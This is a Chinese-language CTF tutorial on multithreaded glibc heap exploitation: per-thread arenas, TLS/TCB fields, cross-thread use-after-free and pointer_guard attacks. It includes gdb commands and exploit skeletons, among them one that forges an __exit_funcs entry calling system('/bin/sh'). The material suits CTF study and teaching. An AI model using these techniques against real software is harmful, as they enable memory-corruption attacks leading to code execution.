---
title: "CTF Pwn - 多线程堆、TLS 与 per-thread arena 利用"
categories: ["pwn"]
topics:
  - "pthread TLS"
  - "fs:0 TCB"
  - "per-thread arena"
  - "heap_info"
  - "tcache 多线程"
  - "PTR_MANGLE"
signals:
  - "题目 binary 调用 pthread_create，存在并发路径"
  - "malloc 返回地址在不同线程差异巨大，与主堆不连续"
  - "崩溃栈里出现 arena_get / _int_malloc 的 arena 竞争路径"
  - "题面要求两个线程配合做堆喷或 UAF"
  - "需要覆盖退出路径的 __exit_funcs 或 stack_guard 值"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - 多线程堆、TLS 与 per-thread arena 利用

> **适用版本**：glibc 2.27-2.42（arena 上限与 tcache key 检查随版本变化，需实测）
> **最后更新**：2026-12-09
> **覆盖**：pthread TLS 与 TCB、per-thread arena/heap_info 结构、多线程 tcache 行为、跨线程 UAF、PTR_MANGLE 与 TLS 攻击面
> **参考**：glibc malloc/arena.c 与 elf/dl-tls.c 源码、sploitfun 的 glibc malloc 系列、pwndbg 文档

**与既有文章的分工**：`pwn-heap-glibc.md` 与 `pwn-heap-grooming-deep.md` 讲单线程 glibc 堆，`pwn-race-condition.md` 讲通用竞态；本文专攻多线程环境下的分配器差异（per-thread arena）与 TLS 结构利用。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

多线程堆题的入口判断：先看二进制是否链接 pthread 并调用 `pthread_create`，再在不同线程里分别触发 malloc 并记录返回地址。如果两个线程的堆地址一个落在 brk 区（形如 0x55/0x56 开头紧跟 binary），另一个落在 mmap 区（0x7f 开头且远离 libc），基本可以确定存在 per-thread arena，后续所有堆布局推理都要按"每个线程一个 arena"重做。

**信号一：题目 binary 调用 pthread_create，存在并发路径。**
静态链接或动态链接都可能。看 `pthread_create` 的 start_routine 参数确认有几个工作线程、入口函数做什么；用 `ldd` 和字符串里的错误信息辅助确认 glibc 而非 musl（musl 用完全不同的分配器，见文末对比）。此时要立刻检查：是否有一处内存在线程 A 写、线程 B 释放或重用的交错窗口。

**信号二：malloc 返回地址在不同线程差异巨大，与主堆不连续。**
主线程第一次 malloc 走 `sbrk` 扩展 main arena；新线程 malloc 时 main arena 被 lock 或已存在竞争，走 `_int_new_arena`：`mmap` 一块 `HEAP_MAX_SIZE` 对齐的内存（64 位下 64MB 对齐），在其中划出 `heap_info` + 新 `malloc_state`。所以线程堆地址形如 0x7f????0000000（低 26 位为零），一眼可辨。

**信号三：崩溃栈里出现 arena_get / _int_malloc 的 arena 竞争路径。**
`arena_get` 是 malloc 的第一步：尝试原子地 lock 旧的 arena，失败则走 `arena_get2`，尝试 reuse 被释放的 arena、按 ncores 上限决定是否新建。如果崩溃点在这里，说明堆指针在线程间被传递后，`heap_for_chunk` 反查出了错误的 arena，或者 UAF 指针在线程退出时被 `tcache_thread_shutdown` 回收进了 fastbin，另一线程按 tcache 语义访问它。

**信号四：题面要求两个线程配合做堆喷或 UAF。**
典型题面："线程 A 负责解析输入并分配对象，线程 B 定期清理过期对象"。清理即 free，解析即 alloc，中间没有锁或锁粒度不足——跨线程 use-after-free。这类题的关键不是新原语，而是把"另一个线程"当作不可控的并发触发器。

**信号五：需要覆盖退出路径的 __exit_funcs 或 stack_guard 值。**
程序结束时 `__run_exit_handlers` 依序调用 `__exit_funcs` 链表里的函数，函数指针全部经过 `PTR_DEMANGLE`（pointer_guard 异或 + 循环右移）；`stack_guard` 则是 canary 的源头，`setjmp/longjmp` 的 jmp_buf 里 saved SP/PC/FP 同样被 mangle。这些值全部存在 TCB（fs:0x30 附近），是"已知任意写但缺 libc 基址"时的高价值目标。

Triage 决策（按序命中即停）：

1. 先确认是否真有多线程 malloc 路径：任一线程跑一次 malloc，地址不在主堆且 64MB 对齐 → 走 per-thread arena 路线，进入本文核心知识点 2/3。
2. 若堆喷数据"在另一个线程看不到" → 是 tcache 不共享问题，不是失败；改为同线程喷或利用 fastbin 回流，进入核心知识点 4。
3. 若崩溃/异常集中在 exit、pthread_cancel、线程退出阶段 → 走 TLS/`__exit_funcs` 路线，进入核心知识点 6/7。
4. 若有任意写但拿不到 libc 版本/基址，且题目给 pthread → 优先攻 `pointer_guard`，用它伪造 exit_funcs 条目，进入核心知识点 6。
5. 若实际反查后确认全程单线程、单一 arena → 本文退化为普通堆题，改用 `pwn-heap-glibc.md` 的常规链。

## 核心知识点

### 1. pthread TLS 与 TCB：fs:0 是整个攻击面的入口

x86_64 下每个线程的 `%fs` 段基址指向自己的 TCB（Thread Control Block），i386 下是 `%gs`。TCB 第一个成员是 `tcbhead_t`：

```c
typedef struct {
  void *tcb;            /* 指向 TCB 自身, fs:0x00 */
  dtv_t *dtv;           /* 动态 TLS 向量, fs:0x08 */
  void *self;           /* self 指针, fs:0x10, 线程结构 thread* 的开头 */
  int multiple_threads; /* 有 >1 线程则置 1, 影响 cancel/singal 路径 */
  int gscope_flag;
  uintptr_t sysinfo;
  uintptr_t stack_guard;   /* fs:0x28, canary 的源头 */
  uintptr_t pointer_guard; /* fs:0x30, PTR_MANGLE 的密钥 */
  /* 之后是 vgetcpu_cache、feature_1 等 */
} tcbhead_t;
```

```gdb
# pwndbg 一条命令看全 TLS 头
pwndbg> tls
# 或手动：
pwndbg> p *(tcbhead_t *)$fs_base
pwndbg> x/2gx $fs_base+0x28    # stack_guard, pointer_guard
pwndbg> p ((tcbhead_t *)$fs_base)->dtv
```

静态 TLS（程序与已加载模块的 TLS）在映射线程时就位，访问编译成 `mov rax, fs:offset`，不经过任何函数；dynamic TLS（`dlopen` 带拓展的模块）则要通过 `__tls_get_addr` 查 DTV。攻击意义：覆盖 dtv 指针可以把"某模块的 TLS 变量"重定向到伪造内存；覆盖 self 可以在 cancel 路径里让 pthread 结构被伪造。

失败分支：目标是静态链接且 stripped，`$fs_base` 能拿到但结构体名打印不出——直接按固定偏移读，2.27-2.42 上 stack_guard/pointer_guard 偏移一直是 0x28/0x30（i386 为 0x14/0x18）。

### 2. per-thread arena：heap_info 与 malloc_state 的嵌套

64 位 glibc 中，main arena 是 libc 里的全局 `malloc_state`；每个新线程首次 malloc 竞争失败后调用 `_int_new_arena`：

- `mmap` 一块按 `HEAP_MAX_SIZE`（64 位 = 2 * DEFAULT_MMAP_THRESHOLD_MAX = 64MB，即 0x4000000）对齐的区域；
- 区域开头放 `heap_info`，随后是新 `malloc_state`，再往后是 top chunk。

```c
typedef struct _heap_info {
  mstate ar_ptr;        /* 拥有此 heap 的 arena */
  struct _heap_info *prev; /* 同一 arena 的上一个 heap(arena 扩容时成链) */
  size_t size;          /* 当前 heap 的大小(bytes) */
  size_t mprotect_size;
  /* 后跟 page 对齐 pad, 2.35+ 有 pagesize 字段 */
} heap_info;
```

arena 总数上限：`narenas_limit = NARENAS_FROM_NCORES(n) = 8 * n`（64 位，32 位为 2*n），超过后新线程只能"抢"已有 arena（`reused_arena` 按时钟轮转挑最久未用的）。`MALLOC_ARENA_MAX` 环境变量可以直接设死这个上限，`MALLOC_ARENA_TEST` 是启用 limit 检查前的阈值。

```gdb
pwndbg> arenas          # 列出所有 arena 的 malloc_state 地址
pwndbg> arena 1         # 查看指定 arena
pwndbg> heap 0x7f1234000000   # 打印该 heap_info 与块布局
```

失败分支：Arena 数量被 MALLOC_ARENA_MAX=1 锁死或线程数超过 8*ncores 时，多个线程共享一个 arena——此时"跨线程地址不同"的信号不会出现，别误判为单线程，用 `arenas` 数一下确认。

### 3. arena_for_chunk 地址反查：一个位运算定位 heap_info

glibc 对普通 chunk 求 arena 的完整逻辑是 `arena_for_chunk`：若 size 字段的 NON_MAIN_ARENA 位（0x4）未置位 → main arena；否则 `heap_for_chunk(ptr)` = ptr & ~（HEAP_MAX_SIZE-1），再取该处 `heap_info.ar_ptr`。mmapped chunk（IS_MMAPPED 位）则走 munmap 路径，无 arena。

```python
# 64 位: HEAP_MAX_SIZE = 0x4000000, 掩码取反
HEAP_MAX_SIZE = 0x4000000
chunk = 0x7f1234567890
heap_base = chunk & ~(HEAP_MAX_SIZE - 1)
# 0x7f1234567890 & ~0x3ffffff = 0x7f1234000000
# heap_info 就在 heap_base: ar_ptr @ +0x00, prev @ +0x08,
#                         size @ +0x10, mprotect_size @ +0x18
# 伪造 arena 的充要条件: 控制 heap_base 处 0x00 的 ar_ptr
```

示例计算：chunk 地址 0x7f1234567890，低 26 位 0x567890 被清零 → heap_info 位于 0x7f1234000000，其 `ar_ptr` 指向本线程 arena 的 `malloc_state`。题目若给出任意"线程堆内地址"，可直接心算出 heap_info 与 arena；反过来，只要能写 heap_base+0x00，就握住了这条 malloc 路径认定的 arena——伪造 arena 技巧的落点。

失败分支：32 位题 HEAP_MAX_SIZE = 0x100000（1MB），沿用 0x4000000 反查会错位一整页以上；另外 main arena 的 chunk 无 NON_MAIN_ARENA 位，位运算对它无意义。

### 4. 多线程 tcache：tcache_perthread_struct 与 key 检查

tcache 是 per-thread 的：结构体本身（64 位下 0x290 字节，2.30+ 为 `counts[64]` uint16 + `entries[64]` 指针）是各线程 arena 里第一个分配出的 chunk，`thread_arena`/`tcache` 都是 TLS 变量。因此线程 A free 进 tcache 的块，线程 B 的 malloc **永远看不见**；B 要拿到它，只能等 A 的线程退出触发 `tcache_thread_shutdown`，把 tcache 里的条目按大小倒进 arena 的 fastbin/smallbin/largebin，此后才对全进程可见。

```python
# 2.29+: tcache key 防双释放
# free 时: e->key = tcache_key(随机值)
# 再 free 时: e->key == tcache_key 则扫链确认 double free
# 绕法(经典): free(a); free(b); free(a)  -> a 进 tcache 两次中间隔着 b
# 多线程新绕法: 线程 A free(a) 后线程退出, key 字段被 fastbin fd 覆盖,
#              key 检查天然失效; 线程 B 再 free(a) 不会命中 tcache 双释放检测
```

```gdb
pwndbg> tcache          # 当前线程 tcache, 需要 set scheduler-locking 定住线程再看
pwndbg> threads
pwndbg> thread 2
pwndbg> tcache
```

多 arena 下 tcache 还带来碎片化：同一逻辑对象池散落在多个 arena 的 tcache 里，题目设置的"填满 tcache 7 个"在别的线程根本不成立。堆喷必须与目标对象在同一线程（同 tcache）执行，或者刻意利用退出倒灌把数据集中到目标线程可见的 bin。

失败分支：在线程 B 里喷 100 个块想覆盖线程 A 释放的对象，喷完毫无效果——因为它们进了 B 的 arena/tcache，与 A 的堆物理隔离；必须由 A（或退出倒灌）完成重分配。

### 5. 跨线程 UAF：线程 A 释放、线程 B 重分配的交错利用

题面典型结构：线程 A parse→alloc，线程 B 定期 free。释放与重用之间天然存在时间窗，且两个线程的 malloc 来自不同 arena，这让传统的"同线程 tcache 串改"失效，反而出现新姿势：

1. A free(obj) → obj 进 A 的 tcache（B 看不见）；
2. A 线程被 cancel/退出 → `tcache_thread_shutdown` 把 obj 倒进 arena fastbin，key 字段被 `fd` 覆盖；
3. B malloc 同尺寸 → 从 fastbin 拿到 obj，B 的数据覆盖 A 遗留的函数指针；
4. A 若未真正退出（题面是 detach 重启线程），A 的旧引用继续使用 obj → UAF 触发。

另一种常见变体：A、B 共享 main arena（MALLOC_ARENA_MAX=1 或恰好竞争共享），此时 fastbin/tcache 依旧 per-thread，但 unsorted/small bin 共享——free 进 unsorted 的块可被另一线程立即切分重用，UAF 窗口不经过 tcache。

```python
# pwntools 骨架: 双线程 UAF 的交错驱动
# A 线程: 1) 分配 victim  2) 触发"过期"让 B 释放它  3) 仍用 victim
# B 线程: 定时器驱动, 每轮 free 过期对象
io = remote(host, port)
for _ in range(8):
    io.sendline(b"alloc")          # A: 填 tcache, 抬 fastbin 状态
io.sendline(b"free-victim")        # 交给 B 的清理逻辑
io.sendline(b"spray-b")            # 在 B(或倒灌后的共享 bin)中重分配
io.sendline(b"use-victim")         # A 用旧指针 -> 命中 B 的数据
```

失败分支：两线程速度失衡，B 在 A 记录指针之前就 free+realloc 完成，导致 A 拿到的指针一开始就是"新对象"，UAF 静默变成普通逻辑——加日志编号对象（打印 idx 与内容）确认覆盖真的发生。

### 6. PTR_MANGLE 与 __exit_funcs：pointer_guard 伪造控制流

glibc 对退出/跳转类函数指针统一 `PTR_MANGLE`：`xor fs:pointer_guard; rol 0x11`（x86_64），反向 `PTR_DEMANGLE` 为 `ror 0x11; xor pointer_guard`。被 mangle 的目标包括：`__exit_funcs` 链表中每个条目的 func、`atexit/on_exit/__cxa_atexit` 注册的函数、`setjmp` 保存的 PC/SP/FP、`__libc_atexit` 等。`__exit_funcs` 条目结构：

```c
struct exit_function {
  long int flavor;         /* ef_free=0, ef_us=1, ef_on=2, ef_at=3, ef_cxa=4 */
  union { void (*at)(void); struct { ef_cxa_t func; void *arg; void *dso_handle; } cxa; } func;
};
/* 调用时: PTR_DEMANGLE 后 flavor==4 传 arg, ==3 无参调用 */
```

攻击两分支：拿到 pointer_guard 泄露 → 本地 `mangle = rol(addr ^ guard, 0x11)` 直接伪造任意目标；拿不到泄露 → 覆写 TCB 的 `pointer_guard`（fs:0x30）为已知值，再伪造 exit_funcs 条目，demangle 后得到想要的地址。与 FSOP 联动：pointer_guard 在手时，伪造 `_IO_FILE` 相关跳转/`__exit_funcs` 指向 `system` 的 mangle 值即可，不必再依赖 vtable 合法区检查内的 gadget。

```python
def rol(x, n, bits=64): return ((x << n) | (x >> (bits - n))) & (2**bits - 1)
def ror(x, n, bits=64): return ((x >> n) | (x << (bits - n))) & (2**bits - 1)
def mangle(ptr, guard):  return rol(ptr ^ guard, 0x11)
def demangle(m, guard):  return ror(m, 0x11) ^ guard
# 已知密钥时验证: 泄露一个现存 exit 条目 -> demangle 得 printf 等 -> guard 反推正确
```

失败分支：2.27 之前 pointer_guard 偏移不同且部分版本 i386 使用 `rol 0x9/xor gs:0x18`；写错旋转量 demangle 出垃圾地址，程序 exit 直接段崩——先拿一个已知 atexit 条目做 demangle 校验再伪造。

### 7. 退出路径的 arena 遍历与 malloc_consolidate 竞态

两个 exit 期攻击面：其一，`__run_exit_handlers` 之后 `exit` 调 `_IO_cleanup`（FSOP 经典入口），若题目在 handler 里还有一次 malloc/free，unsorted bin 攻击可以顺势做；其二，线程退出时 `free_stacks`/`__nptl_deallocate_tsd` 与 arena 的 `tcache_thread_shutdown` 交错：tcache 条目被逐个 free 进 arena，此时若 arena 正被另一线程 `malloc_consolidate`（把 fastbin 合并进 unsorted），同一 chunk 会在两条路径同时被搬动——用调试器锁线程单步可以把竞态变成确定态。

```gdb
gdb> set scheduler-locking step   # 只放行被调试线程
gdb> b tcache_thread_shutdown
gdb> b malloc_consolidate
gdb> c        # 命中 shutdown 后单步观察每个 entry 进 fastbin 的顺序
gdb> set scheduler-locking off     # 观察完放开, 复现真实交错
```

竞态利用模式：让线程 B 恰在 A 的 tcache 倒灌中途执行同 size 的 malloc，从 fastbin 拿到"正在被倒灌"的 chunk，其 fd 指向 tcache 尚未清空的下一个条目——等价于一次受控的 fastbin 串联，可用来做 fastbin dup 的变体。

失败分支：竞态窗口太窄总是错过——用 `set scheduler-locking step` 人为放慢对端线程，或给 B 侧 malloc 加大循环重试（数百次）统计命中率，命中即可稳定复现。

## 攻击链与解题流程

### Step 1：确认线程模型与 arena 布局

**目的**：确定线程数、各自的入口函数、以及哪些线程真的执行 malloc，圈定"地址差异"信号是否成立。
**命令**：

```bash
checksec ./chal; ldd ./chal          # 确认动态 glibc
strings ./chal | grep -i pthread
gdb ./chal -ex 'b pthread_create' -ex run -ex 'info registers rdi rsi rdx'
# pwndbg: 运行到稳定后
pwndbg> threads
pwndbg> thread apply all bt 5        # 每个线程在做什么
```

**失败分支**：`ldd` 显示 musl（如 Alpine 环境）→ 本文不适用，转 `pwn-nonglibc-heap.md`。

### Step 2：测绘各线程堆基址与 heap_info

**目的**：拿到每个线程 arena 的地址、heap_info 位置，验证 64MB 对齐规律，为后续反查与伪造打表。
**命令**：

```gdb
pwndbg> arenas
pwndbg> heap <thread-heap-base>
# 在每个线程上下文里各 malloc 一次并记录返回值:
pwndbg> thread 2
pwndbg> p (void*)malloc(0x40)
# 手工验证反查: 返回值 & ~0x3ffffff 应命中 heap_info, +0x00 处是 ar_ptr
```

**失败分支**：线程堆不是 64MB 对齐（32 位程序 1MB 对齐，或 glibc 老版本常量不同）→ 用 `p sizeof(long)` 与 `p HEAP_MAX_SIZE`（带符号时）校准掩码。

### Step 3：构造跨线程 UAF / 重分配原语

**目的**：把"线程 B 清理、线程 A 使用"交错窗口变成可重复触发的原语：A 记录 victim 指针 → B 释放 → B 或倒灌后的共享 bin 重分配为受控数据。
**命令**：

```python
# 以题目的命令行菜单为准, 伪代码:
alloc(0, 0x60, b'A'*8)      # A 线程建 victim
trigger_cleanup()           # 让 B 的定时/条件清理释放 victim
spray(0x60, pwn_data)       # 同线程或倒灌后重分配
use(0)                      # A 按旧指针使用 -> UAF 生效
```

**失败分支**：B 的重分配进了自己的 tcache 而 victim 留在 A 的 tcache，覆盖不发生 → 逼 A 线程退出让 tcache 倒灌，或改用 unsorted bin（共享）路径喂 victim。

### Step 4：泄露 pointer_guard / stack_guard 与 libc

**目的**：为伪造 exit 条目或 canary 攻击拿密钥；顺带确认 libc 版本决定 PTR_MANGLE 旋常量。
**命令**：

```gdb
pwndbg> tls
pwndbg> x/2gx $fs_base+0x28
# 若有任意读: 从已知 TCB 泄露; 若有 exit 条目泄露:
gdb> b __run_exit_handlers
gdb> x/4gx &__exit_funcs          # 顺链找到 entry, 取 mangled func 做密钥校验
```

**失败分支**：只能写不能读 → 反向路线：直接覆盖 fs:0x30 的 pointer_guard 为已知值（如 0），伪造条目按 mangle(addr,0) 计算，不依赖泄露。

### Step 5：覆盖 __exit_funcs / TCB 完成控制流

**目的**：把伪造的 mangled 函数指针与参数写进 exit 链（flavor=ef_cxa 时 arg 一并受控），或覆写 dtv/self 制造 TLS 级别的二次利用。
**命令**：

```python
guard = leaked_pointer_guard
entry_flavor = 4                       # ef_cxa: func(arg)
mangled_system = mangle(libc.sym['system'], guard)
write(next_entry_off + 0x00, p64(entry_flavor))
write(next_entry_off + 0x08, p64(mangled_system))
write(next_entry_off + 0x10, p64(next(libc.search(b'/bin/sh\x00'))))
# 触发程序正常 return / exit(0)
```

**失败分支**：写完后程序在 exit 前因别的路径崩溃 → 检查 flavor 与字段布局是否随版本变化（用 gdb 在 `__run_exit_handlers` 单步核对一次真实条目的内存形状）。

### Step 6：时序稳定与收尾验证

**目的**：竞态命中率的工程化：固定交错顺序、离线复算堆布局，最终拿到 shell。
**命令**：

```gdb
gdb> set scheduler-locking step      # 调试期冻结交错, 逐步验证每步假设
gdb> set detach-on-fork off
# 远程实测: 大循环重试 + 计数器确认
for i in $(seq 1 300); do python3 solve.py --try $i && break; done
```

**失败分支**：本地稳、远程命中率极低 → 检查远程核数（`8*ncores` 影响 arena 数）与线程调度差异，用任务绑定/延时代码块把窗口拉宽，而不是盲目加次数。

## 常见变体与绕过

- **arena 数被 MALLOC_ARENA_MAX 压到 1**：多线程共享 main arena，地址差异信号消失，但 tcache 仍 per-thread——UAF 要改走 unsorted/small bin 共享区。
- **NON_MAIN_ARENA 位被 UAF 篡改**：chunk 的 arena 归属判定被改，free 时 `heap_for_chunk` 反查到伪造 heap_info → House of Mind 类技巧在多线程题里复活，落点是可写区域按 HEAP_MAX_SIZE 对齐处放假 ar_ptr。
- **tcache 倒灌竞态（2.29+）**：线程退出把 tcache 倒进 fastbin 的瞬间，key 字段被 fd 覆盖，tcache 双释放检测形同虚设，可与另一线程的 malloc 形成 fastbin-dup。
- **musl 目标**：musl mallocng 无 arena/TCB ptr_mangle 概念（meta/group 结构完全不同），本文全部技巧不迁移，直接转 `pwn-nonglibc-heap.md`。
- **覆盖 dtv 而非 exit**：目标模块用 dynamic TLS（dlopen 加载）时，篡改 DTV 项把它的 TLS 变量重定向到受控内存，常用于无 heap 指针可用的"纯 TLS"题。
- **静态链接 + pthread**：`__libc_freeres` 不可用、exit 链更短，但 TCB 偏移不变，pointer_guard 路线依旧成立。

## 工具与脚本模板

pwndbg 对多线程堆有原生支持，常用命令速查：

```gdb
pwndbg> arenas            # 全部 arena 列表
pwndbg> arena [n]        # 查看 arena 的 bins/flags
pwndbg> heap <base>      # 打印 heap_info 块布局
pwndbg> tcache           # 当前线程 tcache
pwndbg> tls              # TCB 概览(含两个 guard)
pwndbg> threads / thread <n>
pwndbg> set scheduler-locking step|off|on
```

gdb 原生多线程调度要点：`set scheduler-locking on` 全面冻结、`step` 单步时只放当前线程（验证竞态首选）、`replay` 记录回放（gdb `record` + `rr` 在竞态题里价值极大）。断点脚本模板：

```gdb
set pagination off
set scheduler-locking step
b _int_malloc
b arena_get
b tcache_thread_shutdown
commands 3
  silent
  printf "tcache shutdown @ arena %p\n", thread_arena
  continue
end
run
```

pwntools 侧：`pwnlib.gdb.attach(io, gdbscript=...)` 时把上述 `set scheduler-locking` 一并传入；对远程竞态题，在 exploit 里加"里程碑打印"（每次 alloc/free 输出索引），事后比对交错顺序。musl 一句话对比：musl 的 mallocng 以 meta/group 链组织、无 per-thread arena 与 PTR_MANGLE 语义，本文体系整体不适用，详见 `pwn-nonglibc-heap.md`。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
| --- | --- | --- |
| 用主堆经验套线程堆 | 在线程堆上做 unsorted bin attack 无效或崩在奇怪位置 | 线程堆 chunk 的 arena 判定走 heap_for_chunk，先 `arenas` 确认归属再选链 |
| 跨线程堆喷 | 喷了几百个块覆盖不到 victim | tcache/arena 均不共享，改同线程喷或利用退出倒灌 |
| 64MB 掩码用错 | heap_info 反查偏到空页 | 64 位 0x4000000、32 位 0x100000，用 `& ~(...) & HEAP_MAX_SIZE-1` 校准 |
| PTR_MANGLE 旋常量记错 | demangle 得到乱地址，exit 崩溃 | x86_64 为 rol/ror 0x11，i386 为 0x9/0x11 视版本，先 demangle 已知条目验证 |
| tcache key 以为全局 | 跨线程 free 未触发 double free 检测而误判保护不存在 | key 比较的是本线程 tcache_key，线程退出倒灌后 key 被覆盖属预期 |
| 忽略 NON_MAIN_ARENA 位 | free 一个"线程堆 chunk"却进了 main arena 的 bin | 检查 size 字段 bit2；被 UAF 改位时 free 会反查伪造 heap_info |
| 竞态只在本地命中 | 远程复现率趋近 0 | 用 scheduler-locking 离线推演顺序，远程加窗口对齐（sleep/自旋）而非加次数 |
| guard 偏移套用 32 位值 | 覆盖 pointer_guard 无效果 | i386 在 gs:0x14/0x18，先 `p $gs_base` 确认段寄存器再读写 |

## 进阶方向

- House of Mind（NON_MAIN_ARENA + 伪造 heap_info → 假 arena）在多线程堆天然有落点，研究其与 fastbin attack 的组合。
- `__libc_freeres` 全 arena 遍历路径（arena 链表头 `free_list`）的利用：伪造 arena 挂入 free_list 触发释放时写。
- dynamic TLS 深挖：`_dl_add_to_slotinfo` 与 surplus TLS 溢出（CVE-2024-lookalike 的 dlopen TLS 题型）。
- rr / gdb record 全程录制竞态，把"概率利用"重构为"确定性利用"的工程方法。
- 各发行版内核 `set_tid_address` 与 nptl TCB 分配（`allocate_stack`）的关系：TCB 本身也是一块可攻击的堆/映射内存。
- glibc 2.42+ 的 malloc 调整（tcache 计数、arena 策略微调）对本文各技巧的影响面梳理。

## 参考来源

1. [MallocInternals - glibc Wiki](https://sourceware.org/glibc/wiki/MallocInternals) 访问于 2026-12-09
2. [pwndbg - GDB for exploit developers](https://github.com/pwndbg/pwndbg) 访问于 2026-12-09
3. [Understanding glibc malloc - sploitfun](https://sploitfun.wordpress.com/2015/02/10/understanding-glibc-malloc/) 访问于 2026-12-09
4. [glibc malloc/arena.c 源码 - Bootlin Elixir](https://elixir.bootlin.com/glibc/latest/source/malloc/arena.c) 访问于 2026-12-09
5. [glibc elf/dl-tls.c 源码 - Bootlin Elixir](https://elixir.bootlin.com/glibc/latest/source/elf/dl-tls.c) 访问于 2026-12-09
6. [glibc 官方主页（源码与发布）](https://sourceware.org/glibc/) 访问于 2026-12-09
